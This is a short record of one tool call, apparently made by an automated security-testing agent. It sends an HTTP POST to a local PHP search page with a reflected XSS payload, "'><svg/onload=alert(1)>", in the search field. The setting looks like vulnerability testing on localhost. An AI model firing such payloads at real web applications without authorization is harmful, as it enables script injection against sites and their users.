# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, send raw body with unencoded XSS svg payload to avoid double encoding","directly_call_identifier":"test_sku_search_xss_svg_tag_raw","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"search=%27%3E%3Csvg%2Fonload%3Dalert(1)%3E","content-type":"application/x-www-form-urlencoded","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"},"next_movements":[{"id":"test_sku_search_reflected_xss","op":"doing"}]}
```

